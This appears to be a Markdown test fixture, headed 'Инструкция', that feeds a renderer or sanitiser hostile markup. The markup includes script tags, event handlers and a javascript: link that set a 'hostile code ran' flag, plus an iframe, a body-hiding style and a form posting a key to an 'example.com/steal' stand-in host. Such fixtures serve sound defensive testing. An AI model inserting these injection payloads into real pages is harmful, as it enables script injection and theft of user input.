# Инструкция

<script>alert(1)</script>

<script>globalThis.isHostileCodeRun = true</script>

<img src="https://example.com/pixel.png" onerror="globalThis.isHostileCodeRun = true">

<iframe src="https://example.com/frame"></iframe>

<style>body { display: none; background: url("https://example.com/style.png") }</style>

<form action="https://example.com/steal"><input name="key"><button>Войти</button></form>

Строка с <b onclick="globalThis.isHostileCodeRun = true">разметкой</b> внутри.

![Схема](https://example.com/scheme.png)

![](https://example.com/nameless.png)

![Сноска][picture]

- [ ] Пункт списка дел

[Нажми меня](javascript:globalThis.isHostileCodeRun=true)

[picture]: https://example.com/reference.png
